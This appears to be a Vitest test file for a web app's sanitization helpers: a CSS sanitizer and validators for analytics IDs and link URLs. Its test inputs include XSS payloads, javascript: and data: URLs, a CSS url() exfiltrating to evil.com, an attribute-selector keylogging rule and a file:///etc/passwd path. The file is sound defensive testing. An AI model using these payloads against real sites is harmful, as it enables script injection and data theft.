import { describe, it, expect } from "vitest";
import { sanitizeCSS, validateGAId, validateFBPixelId, validateLinkUrl } from "../lib/sanitize";

describe("sanitizeCSS", () => {
  it("strips script injection attempts", () => {
    expect(sanitizeCSS("body { color: red; }</style><script>alert(1)</script>")).not.toContain("<script");
    expect(sanitizeCSS("body { color: red; }</style><script>alert(1)</script>")).not.toContain("</style");
  });

  it("strips javascript: in url()", () => {
    expect(sanitizeCSS("div { background: url(javascript:alert(1)) }")).not.toContain("javascript");
  });

  it("strips expression()", () => {
    expect(sanitizeCSS("div { width: expression(alert(1)) }")).not.toContain("expression");
  });

  it("strips @import", () => {
    expect(sanitizeCSS("@import url('evil.css'); body { color: red; }")).not.toContain("@import");
  });

  it("preserves safe CSS", () => {
    const safe = "body { color: red; background: #000; font-size: 14px; }";
    expect(sanitizeCSS(safe)).toBe(safe);
  });

  it("blocks url() data exfiltration via http/https", () => {
    const result = sanitizeCSS("div { background: url(https://evil.com/?data=secret) }");
    expect(result).not.toContain("https://evil.com");
  });

  it("blocks @charset manipulation", () => {
    expect(sanitizeCSS("@charset 'UTF-7'; body { color: red }")).not.toContain("@charset");
  });

  it("blocks input attribute selector keylogging", () => {
    expect(sanitizeCSS("input[value^='a'] { background: url(log?a) }")).not.toContain("input[");
  });

  it("strips HTML tags from CSS", () => {
    expect(sanitizeCSS("body { color: red } <div>injected</div>")).not.toContain("<div>");
  });
});

describe("validateGAId", () => {
  it("accepts valid GA4 IDs", () => {
    expect(validateGAId("G-ABC123DEF")).toBe("G-ABC123DEF");
    expect(validateGAId("G-12345")).toBe("G-12345");
  });

  it("rejects invalid IDs", () => {
    expect(validateGAId("'); alert(1); //")).toBeNull();
    expect(validateGAId("UA-12345-1")).toBeNull();
    expect(validateGAId("not-a-ga-id")).toBeNull();
    expect(validateGAId("")).toBeNull();
    expect(validateGAId(null)).toBeNull();
  });
});

describe("validateFBPixelId", () => {
  it("accepts valid numeric IDs", () => {
    expect(validateFBPixelId("123456789")).toBe("123456789");
    expect(validateFBPixelId("1234567890123456")).toBe("1234567890123456");
  });

  it("rejects non-numeric IDs", () => {
    expect(validateFBPixelId("abc123")).toBeNull();
    expect(validateFBPixelId("'); alert(1);//")).toBeNull();
    expect(validateFBPixelId("")).toBeNull();
    expect(validateFBPixelId(null)).toBeNull();
  });
});

describe("validateLinkUrl", () => {
  it("accepts http and https URLs", () => {
    expect(validateLinkUrl("https://example.com")).toBe(true);
    expect(validateLinkUrl("http://example.com")).toBe(true);
    expect(validateLinkUrl("https://example.com/path?q=1")).toBe(true);
  });

  it("accepts mailto and tel", () => {
    expect(validateLinkUrl("mailto:test@example.com")).toBe(true);
    expect(validateLinkUrl("tel:+1234567890")).toBe(true);
  });

  it("rejects javascript protocol", () => {
    expect(validateLinkUrl("javascript:alert(1)")).toBe(false);
  });

  it("rejects data protocol", () => {
    expect(validateLinkUrl("data:text/html,<script>alert(1)</script>")).toBe(false);
  });

  it("rejects invalid URLs", () => {
    expect(validateLinkUrl("not-a-url")).toBe(false);
    expect(validateLinkUrl("")).toBe(false);
  });
});

describe("sanitizeCSS edge cases", () => {
  it("handles nested injection attempts", () => {
    expect(sanitizeCSS("body { background: url(javas\ncript:alert(1)) }")).not.toContain("javascript");
  });

  it("handles empty input", () => {
    expect(sanitizeCSS("")).toBe("");
  });

  it("handles very long input", () => {
    const longCSS = "body { color: red; } ".repeat(1000);
    expect(() => sanitizeCSS(longCSS)).not.toThrow();
  });

  it("preserves valid CSS with special characters", () => {
    const css = "body { font-family: 'Helvetica Neue', sans-serif; }";
    expect(sanitizeCSS(css)).toContain("Helvetica Neue");
  });
});

describe("validateLinkUrl edge cases", () => {
  it("rejects ftp protocol", () => {
    expect(validateLinkUrl("ftp://files.example.com")).toBe(false);
  });

  it("rejects file protocol", () => {
    expect(validateLinkUrl("file:///etc/passwd")).toBe(false);
  });

  it("accepts URLs with fragments", () => {
    expect(validateLinkUrl("https://example.com#section")).toBe(true);
  });

  it("accepts URLs with ports", () => {
    expect(validateLinkUrl("https://example.com:8080/path")).toBe(true);
  });

  it("rejects blob protocol", () => {
    expect(validateLinkUrl("blob:https://example.com/uuid")).toBe(false);
  });
});
